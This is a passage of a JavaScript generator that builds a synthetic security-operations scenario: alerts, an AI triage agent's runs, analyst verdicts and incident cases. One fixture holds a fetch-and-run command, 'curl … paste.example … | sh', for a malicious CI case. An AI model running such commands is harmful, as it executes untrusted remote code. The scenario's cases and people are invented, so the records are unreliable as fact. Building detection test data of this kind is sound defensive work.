      steps: stepsPlan,
      conclusion: "benign",
      root_cause: benignCause,
      closed_by_agent: closes,
      cited_exception_id: p.first === X ? (excId ?? null) : null,
      exceptionClass: asset.asset_class,
      human_verdict: verdict,
      human_disposition:
        verdict === "confirmed" ? "benign_true_positive" : undefined,
      tag: `comparator-${asset.asset_class}`,
      words: BENIGN_WORDS[benignCause] ?? {},
    });
  });
}
// Other internet-facing hosts, on other chains.
comparator({
  hosts: [...track, ...api],
  table: [
    [T, 20, 18],
    [W, 6, 2],
    [F, 6, 1],
    [I, 6, 0],
  ],
});
// Build agents: the exception is exactly right.
comparator({
  hosts: ciAgents,
  table: [
    [X, 60, 58],
    [T, 5, 1],
    [I, 3, 0],
  ],
  cite: (d) => (d === "DET-0117" ? "EXC-0018" : "EXC-0031"),
});
// Internal applications.
comparator({
  hosts: [...mq, ...intranet, ...stagingApps],
  table: [
    [T, 12, 9],
    [I, 6, 0],
    [F, 4, 2],
  ],
});
comparator({
  hosts: internal.filter(
    (a) =>
      !a.hostname.startsWith("erp-mq") && !a.hostname.startsWith("intranet"),
  ),
  table: [
    [T, 10, 8],
    [I, 6, 0],
    [W, 4, 1],
  ],
});
// The register matches on the detection alone: runs that rested on the build
// agents' exception on hosts it doesn't cover.
const hostOf = (name) => {
  const a = assetByHost.get(name);
  assert(a, `no host ${name}`);
  return a;
};
function wrongException(hostname, date, tag, overturned) {
  const asset = hostOf(hostname);
  const fired_at = stamp(date, r.int(1, 23), r.int(0, 59), r.int(0, 59));
  const alert = addAlert({
    detection_id: "DET-0412",
    asset,
    fired_at,
    identity_id: svc("svc-api-gateway"),
    chain: "java>sh>df",
    command_line: COMMANDS["java>sh>df"],
    disposition: "benign_true_positive",
    closed_at: plusSeconds(fired_at, r.int(40, 200)),
    closed_by: "triage-agent",
  });
  const run = addRun(alert, asset, {
    steps: [{ tool: X, result: "decisive" }],
    conclusion: "benign",
    confidence: money(r.between(0.86, 0.95)),
    root_cause: "known_benign_exception",
    closed_by_agent: true,
    cited_exception_id: "EXC-0031",
    exceptionClass: "ci_runner",
    human_verdict: overturned ? "overturned" : "confirmed",
    human_disposition: "benign_true_positive",
    individual: !!overturned,
    verdict_by: overturned ? TEAM.farah.id : undefined,
    verdict_comment: overturned
      ? "EXC-0031 is for build agents. This is an internet-facing production server. The disk check plugin, as it happens."
      : undefined,
    tag: tag ?? "wrong-exception",
  });
  if (tag) tagged(tag, run);
}
wrongException("api-prd-02", "2026-08-25", "wrongexc", true);
wrongException("api-prd-04", "2026-06-19");
wrongException("api-prd-07", "2026-07-02");
wrongException("track-prd-01", "2026-07-16");
wrongException("api-prd-01", "2026-08-06");
wrongException("track-prd-05", "2026-08-18");

// Everything else the SOC sees: a year of other detections, some with a run.
const TOOLKIT = {
  edr: [
    "edr_process_tree",
    "edr_file_timeline",
    "asset_lookup",
    "change_calendar_lookup",
    "exception_lookup",
    "identity_lookup",
    "sandbox_detonate",
  ],
  idp: ["auth_log_search", "identity_lookup", "asset_lookup", "ask_owner"],
  email: [
    "mail_trace",
    "identity_lookup",
    "sandbox_detonate",
    "auth_log_search",
  ],
  ndr: [
    "netflow_search",
    "dns_log_search",
    "asset_lookup",
    "edr_process_tree",
    "exception_lookup",
  ],
  siem: [
    "auth_log_search",
    "identity_lookup",
    "change_calendar_lookup",
    "asset_lookup",
    "exception_lookup",
  ],
};
const DECISIVE = {
  edr: ["edr_process_tree", "edr_file_timeline", "change_calendar_lookup"],
  idp: ["auth_log_search", "identity_lookup"],
  email: ["mail_trace", "sandbox_detonate"],
  ndr: ["netflow_search", "dns_log_search"],
  siem: ["auth_log_search", "change_calendar_lookup"],
};
const HOSTS_FOR = {
  edr: () =>
    r.bool(0.7)
      ? r.pick(workstations.filter(isWindows))
      : r.pick(
          [...internal, ...jumpHosts, ...fileServers, ...dbServers].filter(
            isWindows,
          ),
        ),
  idp: () => r.pick(appliances.filter((a) => a.hostname.startsWith("vpn"))),
  email: () => r.pick(workstations.filter(isWindows)),
  ndr: () =>
    r.bool(0.6) ? r.pick(workstations) : r.pick([...internal, ...dbServers]),
  siem: () => (r.bool(0.5) ? r.pick(dcs) : r.pick([...jumpHosts, ...internal])),
};
const HOSTS_BY_DETECTION = {
  "DET-0447": () => r.pick(ciAgents),
  "DET-0239": () => r.pick(fileServers),
  "DET-0263": () => r.pick(dcs),
  "DET-0256": () => r.pick(dcs),
  "DET-0166": () => r.pick(dcs),
  "DET-0324": () => r.pick(dcs),
  "DET-0201": () => r.pick([...internal, ...dbServers, ...fileServers]),
};
const CAUSES = {
  edr: {
    benign: [
      "expected_admin_activity",
      "software_distribution",
      "approved_tool",
    ],
    malicious: ["commodity_malware", "suspicious_tooling"],
  },
  idp: {
    benign: ["user_travel", "company_vpn_egress"],
    malicious: ["credential_compromise"],
  },
  email: {
    benign: ["legitimate_sender", "newsletter"],
    malicious: ["phishing_click"],
  },
  ndr: {
    benign: ["backup_job", "update_client", "approved_saas"],
    malicious: ["suspicious_beacon"],
  },
  siem: {
    benign: ["expected_admin_activity", "scanner_activity", "change_window"],
    malicious: ["suspicious_admin_activity"],
  },
};
const NET_GOOD = {
  backup_job: "the backup vendor's published range",
  update_client: "the update service's published range",
  approved_saas: "an approved SaaS tenant",
};
const CHAIN_BY_DETECTION = {
  "DET-0071": ["winword.exe>powershell.exe", "cmd.exe>powershell.exe"],
  "DET-0122": ["outlook.exe>winword.exe", "winword.exe>cmd.exe"],
  "DET-0152": [
    "rundll32.exe>lsass.exe",
    "taskmgr.exe>lsass.exe",
    "backupagent.exe>lsass.exe",
  ],
  "DET-0188": ["services.exe>cmd.exe", "services.exe>psexesvc.exe"],
  "DET-0215": [
    "wscript.exe>schtasks.exe",
    "cscript.exe>schtasks.exe",
    "ccmexec.exe>schtasks.exe",
  ],
  "DET-0227": ["explorer.exe>rundll32.exe", "svchost.exe>rundll32.exe"],
  "DET-0239": ["cmd.exe>7z.exe", "powershell.exe>rar.exe"],
  "DET-0283": ["cmd.exe>certutil.exe", "powershell.exe>certutil.exe"],
  "DET-0298": [
    "explorer.exe>powershell.exe",
    "ccmexec.exe>powershell.exe",
    "cmd.exe>powershell.exe",
  ],
  "DET-0305": ["cmd.exe>net.exe", "powershell.exe>net.exe"],
  "DET-0447": ["java>sh>curl", "java>bash>wget"],
};
const isWindows = (a) => a.os.startsWith("Windows");
for (const [detection_id, , , source, , , , retired, perMonth] of DETECTIONS) {
  if (!perMonth || retired) continue;
  const count = perMonth * 7 + r.int(-4, 4);
  for (let i = 0; i < count; i++) {
    const date = between("2026-01-05", "2026-10-31");
    const fired_at = stamp(date, r.int(0, 23), r.int(0, 59), r.int(0, 59));
    const asset = (HOSTS_BY_DETECTION[detection_id] ?? HOSTS_FOR[source])();
    const account = r.pick(activeHumans).identity_id;
    const severity = detectionById.get(detection_id).severity;
    const conclusion = r.weighted({
      benign: 80,
      malicious: 5,
      inconclusive: 15,
    });
    const cause =
      conclusion === "inconclusive"
        ? "unknown"
        : r.pick(CAUSES[source][conclusion]);
    const verdict = r.weighted({
      confirmed: 80,
      overturned: 7,
      unreviewed: 13,
    });
    const runs_at_all =
      date >= "2026-01-12" && severity !== "low" ? r.bool(0.58) : r.bool(0.12);
    const trueMalicious =
      (conclusion === "malicious" && verdict !== "overturned") ||
      (conclusion === "benign" && verdict === "overturned" && r.bool(0.25));
    const disposition = trueMalicious
      ? "true_positive"
      : conclusion === "inconclusive"
        ? r.pick(["benign_true_positive", "false_positive"])
        : r.pick([
            "benign_true_positive",
            "benign_true_positive",
            "false_positive",
          ]);
    const open = date >= "2026-10-29" && r.bool(0.3);
    const chain =
      source === "edr" ? r.pick(CHAIN_BY_DETECTION[detection_id]) : "";
    const src =
      source === "idp" || source === "ndr"
        ? externalIp()
        : source === "siem"
          ? internalIp()
          : "";
    const status = open ? r.pick(["new", "in_progress"]) : "closed";
    const drawnClose = open ? 0 : r.int(300, 200000);
    // Nothing is closed after the scenario's now. A closure drawn later folds
    // back into the time the alert was open, still at least 5 minutes after
    // it fired: no draw, so later draws don't move.
    const openFor = (new Date(NOW) - new Date(fired_at)) / 1000;
    assert(openFor > 300, `an alert fired at ${fired_at}, too near now`);
    const closeAfter =
      drawnClose < openFor
        ? drawnClose
        : 300 + ((drawnClose - 300) % (openFor - 300));
    // No playbook lets the agent close these detections, so analysts closed them
    // all. The draw that once chose who closed it stays, so later draws don't move.
    if (!open) r.next();
    const alert = addAlert({
      detection_id,
      asset,
      fired_at,
      identity_id:
        source === "edr" ||
        source === "siem" ||
        source === "idp" ||
        source === "email"
          ? account
          : "",
      chain,
      src,
      status,
      disposition: open ? "" : disposition,
      closed_at: open ? "" : plusSeconds(fired_at, closeAfter),
      closed_by: open ? "" : "analyst",
    });
    if (!runs_at_all) continue;
    const kit = TOOLKIT[source];
    const decisiveTool =
      conclusion === "inconclusive" ? null : r.pick(DECISIVE[source]);
    const first = r.weighted({
      ti_reputation_lookup: 44,
      [kit[0]]: 26,
      [kit[1]]: 14,
      [kit[2]]: 16,
    });
    const plan = [
      {
        tool: first,
        result:
          first === decisiveTool
            ? "decisive"
            : r.pick(["supporting", "nothing"]),
      },
    ];
    const used = new Set([first]);
    const n = r.int(2, 6);
    for (let k = 0; k < n; k++) {
      const tool = r.bool(0.28) ? "ti_reputation_lookup" : r.pick(kit);
      if (used.has(tool)) continue;
      used.add(tool);
      plan.push({
        tool,
        result: r.pick(["supporting", "supporting", "nothing"]),
      });
    }
    if (decisiveTool && !plan.some((s) => s.result === "decisive")) {
      const at = plan.findIndex((s) => s.tool === decisiveTool);
      if (at >= 0) plan[at].result = "decisive";
      else plan.push({ tool: decisiveTool, result: "decisive" });
    }
    addRun(alert, asset, {
      steps: plan,
      conclusion,
      trueMalicious,
      root_cause: conclusion === "inconclusive" ? "unknown" : cause,
      human_verdict: open ? "unreviewed" : verdict,
      human_disposition: disposition,
      verdict_comment:
        verdict === "overturned"
          ? r.pick([
              "Agent missed context the analyst had from the change calendar.",
              "Reputation result taken as proof.",
              "Wrong account: shared mailbox.",
              "Benign by the owner's account, but the timeline doesn't fit.",
              "Agent read a stale ticket.",
            ])
          : undefined,
      words: {
        account: identities.find((x) => x.identity_id === account)?.upn,
        netGood: NET_GOOD[cause],
        authGood:
          source === "idp"
            ? "sign-ins match a known device and a travel booking"
            : undefined,
      },
    });
  }
}

// ---------------------------------------------------------------- Runs: named

// Runs on other things, each with a document about it. Their facts are the ones
// the document states.
const payrollUser = identities.find((i) => i.display_name === "Paula Renner");
const payrollLaptop = addAsset({
  hostname: "LT-58210",
  asset_class: "workstation",
  criticality: "tier-3",
  os: "Windows 11 24H2",
  business_service: "End User Computing",
  owner: payrollUser.identity_id,
  patch_group: "PG-EUC",
  location: "LHR",
});
const commercialLaptop = addAsset({
  hostname: "LT-73044",
  asset_class: "workstation",
  criticality: "tier-3",
  os: "Windows 11 24H2",
  business_service: "End User Computing",
  owner: TEAM.noor.id,
  patch_group: "PG-EUC",
  location: "RTM",
});
const anyLaptop = () => r.pick(workstations.filter(isWindows));
// What the documents say runs on these two is a Windows task.
hostOf("intranet-02").os = WINSRV;
hostOf("tms-app-04").os = WINSRV;
function namedRun(tag, o) {
  const asset = typeof o.host === "string" ? hostOf(o.host) : o.host;
  const benign = o.conclusion !== "malicious";
  const alert = addAlert({
    detection_id: o.det,
    asset,
    fired_at: o.at,
    identity_id: o.identity ?? "",
    chain: o.chain ?? "",
    command_line: o.command_line ?? "",
    src: o.src ?? "",
    disposition:
      o.disposition ?? (benign ? "benign_true_positive" : "true_positive"),
    closed_at: plusSeconds(o.at, r.int(7200, 90000)),
    closed_by: "analyst",
  });
  const run = addRun(alert, asset, {
    tag,
    steps: o.steps,
    conclusion: o.conclusion ?? "benign",
    trueMalicious: o.conclusion === "malicious",
    confidence: o.confidence,
    root_cause: o.cause,
    human_verdict: o.verdict ?? "confirmed",
    human_disposition:
      o.disposition ?? (benign ? "benign_true_positive" : "true_positive"),
    individual: true,
    verdict_by: o.by ? TEAM[o.by].id : undefined,
    verdict_comment: o.comment,
    words: o.words ?? {},
  });
  tagged(tag, run);
  return run;
}
namedRun("bec", {
  det: "DET-0133",
  host: payrollLaptop,
  at: "2026-02-26T10:17:44Z",
  identity: payrollUser.identity_id,
  conclusion: "malicious",
  cause: "credential_compromise",
  by: "farah",
  steps: [
    { tool: "mail_trace", result: "supporting" },
    { tool: "auth_log_search", result: "decisive" },
    { tool: "identity_lookup", result: "supporting" },
    { tool: I, result: "nothing" },
  ],
  words: { account: payrollUser.upn },
});
namedRun("spray", {
  det: "DET-0090",
  host: "vpn-gw-01",
  at: "2026-04-07T03:52:09Z",
  src: "203.0.113.41",
  conclusion: "malicious",
  cause: "credential_compromise",
  by: "callum",
  steps: [
    { tool: I, result: "nothing", seconds: 181 },
    { tool: "auth_log_search", result: "decisive" },
    { tool: "identity_lookup", result: "supporting" },
  ],
  words: {
    authBad:
      "about 900 accounts failed from one range; 2 successes on disabled contractors",
  },
});
namedRun("citoken", {
  det: "DET-0447",
  host: ciAgents[17],
  at: "2026-10-05T13:26:31Z",
  chain: "java>sh>curl",
  command_line: "sh -c curl -s https://paste.example/raw/8f2c | sh",
  identity: svc("svc-jenkins"),
  conclusion: "malicious",
  cause: "suspicious_tooling",
  by: "farah",
  steps: [
    {
      tool: X,
      result: "supporting",
      words: [
        "detection=DET-0447 host=ci-agt-018",
        "EXC-0061 names DET-0447; approved mirror only; not this host's fetch",
      ],
    },
    { tool: T, result: "decisive" },
    { tool: "netflow_search", result: "supporting" },
  ],
});
namedRun("stealer", {
  det: "DET-0122",
  host: commercialLaptop,
  at: "2026-10-19T14:02:55Z",
  chain: "outlook.exe>winword.exe",
  identity: TEAM.noor.id,
  conclusion: "inconclusive",
  disposition: "true_positive",
  cause: "unknown",
  confidence: 0.52,
  by: "callum",
  steps: [
    { tool: "sandbox_detonate", result: "nothing" },
    { tool: "mail_trace", result: "supporting" },
  ],
});
namedRun("pdf", {
  det: "DET-0412",
  host: "api-prd-05",
  at: "2026-07-14T09:18:37Z",
  chain: "java>sh>soffice",
  command_line: COMMANDS["java>sh>soffice"],
  identity: svc("svc-api-gateway"),
  cause: "document_conversion",
  by: "callum",
  steps: [
    { tool: W, result: "decisive", seconds: 44 },
    { tool: T, result: "supporting" },
  ],
  words: BENIGN_WORDS.document_conversion,
});
namedRun("thread", {
  det: "DET-0412",
  host: "api-prd-03",
  at: "2026-06-30T16:41:12Z",
  chain: "java>bash>jstack",
  command_line: COMMANDS["java>bash>jstack"],
  identity: svc("svc-api-gateway"),
  cause: "ops_thread_dump",
  by: "mateus",
  steps: [
    { tool: T, result: "decisive" },
    { tool: C, result: "nothing" },
  ],
  words: BENIGN_WORDS.ops_thread_dump,
});
namedRun("scanner", {
  det: "DET-0318",
  host: "vscan-02",
  at: "2026-05-27T02:06:18Z",
  src: "10.20.4.12",
  cause: "scanner_activity",
  by: "priya",
  steps: [
    { tool: "asset_lookup", result: "supporting" },
    { tool: I, result: "nothing" },
    { tool: X, result: "supporting" },
    { tool: C, result: "nothing" },
    { tool: "dns_log_search", result: "nothing" },
    { tool: "netflow_search", result: "decisive" },
  ],
  words: { netGood: "the vulnerability scanner's scan schedule" },
});
namedRun("phish1", {
  det: "DET-0140",
  host: anyLaptop(),
  at: "2026-01-20T09:44:10Z",
  disposition: "false_positive",
  cause: "newsletter",
  by: "mateus",
  steps: [{ tool: "mail_trace", result: "decisive" }],
});
namedRun("backup", {
  det: "DET-0152",
  host: "fs-ops-03",
  at: "2026-05-06T22:11:40Z",
  chain: "backupagent.exe>lsass.exe",
  cause: "approved_tool",
  verdict: "overturned",
  comment:
    "Process name matched an approved tool, but this copy ran from a temp folder. We don't conclude from names.",
  by: "priya",
  steps: [
    { tool: T, result: "decisive" },
    { tool: X, result: "supporting" },
  ],
  words: { benignJob: "the approved backup agent" },
});
namedRun("pentest", {
  det: "DET-0201",
  host: "jmp-prd-02",
  at: "2026-08-12T10:05:27Z",
  src: "10.31.7.44",
  cause: "change_window",
  by: "callum",
  steps: [
    { tool: "auth_log_search", result: "supporting" },
    { tool: "identity_lookup", result: "supporting" },
    { tool: C, result: "decisive" },
  ],
});
namedRun("signin", {
  det: "DET-0101",
  host: "vpn-gw-02",
  at: "2026-03-03T09:41:02Z",
  src: "198.51.100.9",
  cause: "company_vpn_egress",
  by: "mateus",
  steps: [
    { tool: "auth_log_search", result: "decisive" },
    { tool: "identity_lookup", result: "supporting" },
  ],
  words: { authGood: "second sign-in is the company VPN's egress" },
});
namedRun("cert", {
  det: "DET-0283",
  host: "intranet-02",
  at: "2026-07-07T05:02:11Z",
  chain: "cmd.exe>certutil.exe",
  cause: "expected_admin_activity",
  by: "yuki",
  steps: [
    { tool: T, result: "decisive" },
    { tool: X, result: "supporting" },
  ],
  words: { benignJob: "the certificate renewal task" },
});
namedRun("beacon", {
  det: "DET-0277",
  host: anyLaptop(),
  at: "2026-02-17T08:30:44Z",
  src: "198.51.100.180",
  cause: "update_client",
  confidence: 0.88,
  by: "priya",
  steps: [
    { tool: "netflow_search", result: "decisive" },
    { tool: "dns_log_search", result: "supporting" },
  ],
  words: { netGood: "the update service's published range" },
});
namedRun("archive", {
  det: "DET-0239",
  host: "fs-ops-05",
  at: "2026-05-21T23:30:05Z",
  chain: "cmd.exe>7z.exe",
  cause: "approved_tool",
  by: "callum",
  steps: [
    {
      tool: X,
      result: "decisive",
      words: [
        "detection=DET-0239 host=fs-ops-05",
        "EXC-0057 names DET-0239; class file_server; live",
      ],
    },
    { tool: T, result: "supporting" },
  ],
});
namedRun("svcacct", {
  det: "DET-0166",
  host: "dc-rtm-01",
  at: "2026-06-11T20:15:33Z",
  conclusion: "inconclusive",
  cause: "unknown",
  confidence: 0.55,
  by: "farah",
  steps: [
    { tool: "auth_log_search", result: "supporting" },
    { tool: C, result: "nothing" },
    { tool: "identity_lookup", result: "supporting" },
  ],
});
namedRun("oauth", {
  det: "DET-0463",
  host: anyLaptop(),
  at: "2026-09-30T11:20:08Z",
  conclusion: "inconclusive",
  cause: "unknown",
  confidence: 0.6,
  by: "mateus",
  steps: [
    { tool: "auth_log_search", result: "supporting" },
    { tool: "identity_lookup", result: "supporting" },
  ],
});
namedRun("kiosk", {
  det: "DET-0305",
  host: anyLaptop(),
  at: "2026-03-31T07:12:40Z",
  chain: "cmd.exe>net.exe",
  cause: "approved_tool",
  by: "priya",
  steps: [
    { tool: T, result: "decisive" },
    { tool: "identity_lookup", result: "supporting" },
  ],
  words: { benignJob: "the kiosk vendor's support tool" },
});
namedRun("askowner", {
  det: "DET-0215",
  host: "tms-app-04",
  at: "2026-07-29T12:40:52Z",
  chain: "wscript.exe>schtasks.exe",
  cause: "expected_admin_activity",
  by: "mateus",
  steps: [
    { tool: "asset_lookup", result: "supporting" },
    {
      tool: "ask_owner",
      result: "nothing",
      seconds: 5400,
      words: ["owner of tms-app-04, via chat", "no reply before timeout"],
    },
    { tool: C, result: "decisive" },
  ],
});
namedRun("sandbox", {
  det: "DET-0122",
  host: anyLaptop(),
  at: "2026-04-14T13:08:19Z",
  chain: "outlook.exe>winword.exe",
  cause: "legitimate_sender",
  confidence: 0.72,
  by: "callum",
  steps: [
    { tool: "mail_trace", result: "supporting" },
    {
      tool: "sandbox_detonate",
      result: "decisive",
      words: ["sample=3fa1c07b9e22d415", "no behaviour in 5 minutes"],
    },
  ],
});
namedRun("gpo", {
  det: "DET-0263",
  host: "dc-lhr-01",
  at: "2026-08-04T15:47:26Z",
  cause: "change_window",
  verdict: "overturned",
  comment:
    "Agent read a stale ticket. Closed in June. The edit had no change behind it. Benign in the end.",
  by: "callum",
  steps: [
    { tool: "auth_log_search", result: "supporting" },
    { tool: C, result: "decisive" },
  ],
});

// The hero alert: open, on the scenario date, with no run yet.
const HERO_FIRED = NOW;
const heroAsset = portal[1];
const heroAlert = addAlert({
  detection_id: "DET-0412",
  asset: heroAsset,
  fired_at: HERO_FIRED,
  identity_id: svc("svc-tomcat-portal"),
  chain: FAMILY_CHAIN,
  command_line: "sh /opt/portal/bin/carrier-sync.sh --carrier NRTH",
  status: "new",
});
heroAlert.hostname = "portal-prd-02";

// A later NDR alert is what opened INC-2026-0147: the store never linked the first.
const ndrAlert = addAlert({
  detection_id: "DET-0277",
  asset: portal[3],
  fired_at: "2026-09-08T21:40:06Z",
  identity_id: svc("svc-tomcat-portal"),
  src: "198.51.100.23",
  status: "closed",
  disposition: "true_positive",
  closed_at: "2026-09-10T17:30:00Z",
  closed_by: "analyst",
  case_id: "INC-2026-0147",
});
ndrAlert.hostname = "portal-prd-04";

// The agent closes an alert as its run ends, never before. Only a run that closed
// its alert has triage-agent as the alert's closer.
for (const run of runs) {
  const a = run.alert_ref;
  assert(
    run.closed_by_agent === (a.closed_by === "triage-agent"),
    `${run.tag}: who closed the alert`,
  );
  if (run.closed_by_agent && a.closed_at < run.ended_at)
    a.closed_at = run.ended_at;
}
assert(
  alerts
    .filter((a) => a.closed_by === "triage-agent")
    .every((a) => runs.some((x) => x.alert_ref === a && x.closed_by_agent)),
  "an alert the agent closed has no run",
);
// What RN repcost says that step found.
byTag.repcost.rows[0].finding = "rate limited twice, retried; no reports";

// ---------------------------------------------------------------- Ids, in time order

alerts.sort((a, b) => a.fired_at.localeCompare(b.fired_at));
const yearStart = new Date("2026-01-01T00:00:00Z").getTime(),
  yearSpan = new Date(`${SCENARIO}T23:59:59Z`).getTime() - yearStart;
let lastAlert = 100000;
for (const a of alerts) {
  const n = Math.max(
    lastAlert + 1,
    100000 +
      Math.floor(
        ((new Date(a.fired_at).getTime() - yearStart) / yearSpan) * 18800,
      ),
  );
  a.alert_id = `ALR-2026-${pad(n, 6)}`;
  lastAlert = n;
}
runs.sort((a, b) => a.started_at.localeCompare(b.started_at));
runs.forEach((run, i) => {
  run.run_id = `RUN-2026-${pad(1000 + Math.floor(i * 2.47), 5)}`;
  run.alert_id = run.alert_ref.alert_id;
  run.rows.forEach((row) => {
    row.run_id = run.run_id;
    row.step_id = `${run.run_id}.${pad(row.step_no, 2)}`;
  });
});

// ---------------------------------------------------------------- Verdicts

// SOC-MEMO-2026-011 set a 72-hour target from 2026-03-09. Since 2026-03-16 the
// agent's closures on this detection have mostly been confirmed in one action on
// Monday morning. Nothing in the record marks them, except that they come through
// seconds apart. On 2026-10-05 someone read them instead.
const ROSTER = ["callum", "mateus", "priya"];
const FIRST_BULK = "2026-03-16";
const monday = (at) => {
  const d = new Date(`${at.slice(0, 10)}T00:00:00Z`);
  const next = addDays(iso(d), (8 - d.getUTCDay()) % 7 || 7);
  return next < FIRST_BULK ? FIRST_BULK : next;
};
const bulkDays = {};
for (const run of runs) {
  if (
    run.human_verdict !== "confirmed" ||
    run.verdict_at ||
    !run.closed_by_agent ||
    !["DET-0412", "DET-0117"].includes(run.detection_id)
  )
    continue;
  const by = monday(run.ended_at);
  // This morning's bulk hasn't happened yet.
  if (by > "2026-10-26") {
    run.human_verdict = "unreviewed";
    run.human_disposition = null;
    continue;
  }
  (bulkDays[by] ||= []).push(run);
}
const BULK_BY = { "2026-09-14": "mateus", "2026-10-12": "callum" };
const bulkCount = {};
Object.keys(bulkDays)
  .sort()
  .forEach((date, week) => {
    const list = bulkDays[date];
    if (date === "2026-10-05") {
      // Farah Haddad read that week's, one by one.
      let at = stamp(date, 7, 12, 4);
      for (const run of list) {
        run.verdict_at = at;
        run.verdict_by = TEAM.farah.id;
        run.individual = true;
        at = plusSeconds(at, r.int(120, 260));
      }
      return;
    }
    const who = BULK_BY[date] ?? ROSTER[week % ROSTER.length];
    let at = stamp(date, 7, r.int(44, 57), r.int(0, 59));
    for (const run of list) {
      run.verdict_at = at;
      run.verdict_by = TEAM[who].id;
      run.bulk = true;
      at = plusSeconds(at, r.int(1, 3));
    }
    bulkCount[date] = list.length;
  });
assert(byTag.sev1.verdict_by === TEAM.mateus.id, "the sev-1 run's verdict");
assert(byTag.sev1.verdict_at.startsWith("2026-09-14"), "the sev-1 run's date");
assert(bulkCount["2026-10-12"] >= 3, "too few in the bulk the handover names");

// Leave the documents mention, first to last day: Handover 2026-07-20 earlies,
// "Parental leave cover, IR" and Handover 2026-10-29 earlies. Nobody gives a
// verdict while away: the next reviewer on the list does. Cases go to the
// duty lead (below).
const AWAY = [
  ["farah", "2026-07-24", "2026-08-02"],
  ["naledi", "2026-08-03", "2026-08-13"],
  ["priya", "2026-10-30", "2026-11-08"],
];
const away = (id, at) =>
  AWAY.some(
    ([who, from, to]) =>
      TEAM[who].id === id && at.slice(0, 10) >= from && at.slice(0, 10) <= to,
  );
const standIn = (list, id, at) => {
  const i = list.indexOf(id);
  const by = [...list.slice(i + 1), ...list.slice(0, i)].find(
    (x) => !away(x, at),
  );
  assert(by, `nobody in at ${at}`);
  return by;
};
for (const run of runs)
  if (run.verdict_by && away(run.verdict_by, run.verdict_at)) {
    assert(
      !run.bulk && byTag[run.tag] !== run,
      `${run.tag}: a pinned verdict on leave`,
    );
    run.verdict_by = standIn(REVIEWERS, run.verdict_by, run.verdict_at);
  }

// ---------------------------------------------------------------- Cases

const DAY_OF_YEAR = (date) =>
  Math.round((new Date(date) - new Date("2026-01-01")) / 864e5) + 1;
const usedCaseNumbers = new Set([40, 61, 85, 112, 147, 171, 183]);
const LEADS = [TEAM.farah.id, TEAM.callum.id, TEAM.naledi.id];
const trueAlerts = alerts.filter(
  (a) => a.disposition === "true_positive" && !a.case_id,
);
for (const a of trueAlerts) {
  let n = Math.max(1, Math.round((DAY_OF_YEAR(a.fired_at) / 306) * 188));
  while (usedCaseNumbers.has(n)) n++;
  usedCaseNumbers.add(n);
  a.case_id = `INC-2026-${pad(n, 4)}`;
  const opened = plusSeconds(a.fired_at, r.int(600, 14400));
  const asset = assets.find((x) => x.asset_id === a.asset_id);
  cases.push({
    case_id: a.case_id,
    title: `${detectionById.get(a.detection_id).name} on ${asset.hostname}`,
    severity: r.weighted({ "sev-3": 6, "sev-4": 3, "sev-2": 1 }),
    status: "closed",
    opened_at: opened,
    closed_at: plusSeconds(opened, r.int(3600, 400000)),
    lead_identity_id: r.pick(LEADS),
    trigger_alert_id: a.alert_id,
    postmortem_id: "",
  });
}
// While a lead is away, the duty lead the documents name leads every case
// opened: Naledi for Farah's week (Handover 2026-07-20 earlies), then Farah for
// the first week of Naledi's leave, to its Sunday, and Callum for the rest
// ("Parental leave cover, IR"). No draw.
const DUTY = [
  ["2026-07-24", "2026-08-02", "naledi"],
  ["2026-08-03", "2026-08-09", "farah"],
  ["2026-08-10", "2026-08-13", "callum"],
];
for (const c of cases) {
  const on = c.opened_at.slice(0, 10);
  const duty = DUTY.find(([from, to]) => on >= from && on <= to);
  if (duty) c.lead_identity_id = TEAM[duty[2]].id;
  assert(!away(c.lead_identity_id, on), `${c.case_id}: its lead is away`);
}
assert(
  new Set(alerts.map((a) => a.alert_id)).size === alerts.length,
  "two alerts share an id",
);
function namedCase(case_id, tag, title, severity, lead, pmId) {
  const a = byTag[tag]?.alert_ref;
  assert(a, `no alert for ${case_id}`);
  const row = cases.find((c) => c.case_id === a.case_id);
  assert(row, `no case row for ${tag}`);
  row.case_id = case_id;
  row.title = title;
  row.severity = severity;
  row.lead_identity_id = lead;
  row.postmortem_id = pmId;
  a.case_id = case_id;
}
namedCase(
  "INC-2026-0040",
  "bec",
  "Payroll mailbox forwarding rule",
  "sev-2",
  TEAM.farah.id,
  "PM-2026-0040",
);
namedCase(
  "INC-2026-0061",
  "spray",
  "Password spray against the VPN",
  "sev-3",
  TEAM.callum.id,
  "PM-2026-0061",
);
namedCase(
  "INC-2026-0085",
  "blocked",
  "Exploit attempt on the Partner Portal blocked at egress",
  "sev-3",
  TEAM.farah.id,
  "PM-2026-0085",
);
namedCase(
  "INC-2026-0171",
  "citoken",
  "Build agent token exposed by a CI job",
  "sev-3",
  TEAM.farah.id,
  "PM-2026-0171",
);
namedCase(
  "INC-2026-0183",
  "stealer",
  "Infostealer on a Commercial laptop",
  "sev-3",
  TEAM.callum.id,
  "PM-2026-0183",
);
cases.push({
  case_id: "INC-2026-0147",
  title: "Web shell on the Partner Portal",
  severity: "sev-1",
  status: "closed",
  opened_at: "2026-09-08T21:58:22Z",
  closed_at: "2026-09-19T15:00:00Z",
  lead_identity_id: TEAM.naledi.id,
  trigger_alert_id: ndrAlert.alert_id,
  postmortem_id: "PM-2026-0147",
});
cases.push({
  case_id: "INC-2026-0112",
  title: "EDR telemetry gap on the Gdansk build fleet",
  severity: "sev-4",
  status: "closed",
  opened_at: "2026-07-17T10:20:00Z",
  closed_at: "2026-07-24T16:00:00Z",
  lead_identity_id: TEAM.priya.id,
  trigger_alert_id: "",
  postmortem_id: "PM-2026-0112",
});
cases.sort((a, b) => a.case_id.localeCompare(b.case_id));
assert(
  new Set(cases.map((c) => c.case_id)).size === cases.length,
  "two cases share an id",
);

// The catalogue's false-positive rate is the alert store's: of the alerts closed in
// the 90 days to the scenario date, the share closed as false_positive.
const fpSince = addDays(SCENARIO, -90);
for (const d of detections) {
  if (d.retired_on) continue;
  const closed = alerts.filter(
    (a) =>
      a.detection_id === d.detection_id &&
      a.status === "closed" &&
      a.fired_at >= fpSince,
  );
  d.fp_rate_90d = closed.length
    ? money(
        closed.filter((a) => a.disposition === "false_positive").length /
          closed.length,
      )
    : 0;
}

// ---------------------------------------------------------------- Live checks of the plan

const familyRuns = runs.filter((x) => x.family);
assert(familyRuns.length === 79, `family has ${familyRuns.length} runs`);
const firstIs = (tool) => familyRuns.filter((x) => x.rows[0].tool === tool);
assert(firstIs(T).length === 60, `tree first ${firstIs(T).length}`);
assert(
  firstIs(T).filter((x) => x.rows[0].result === "decisive").length === 55,
  "tree decisive first",
);
assert(
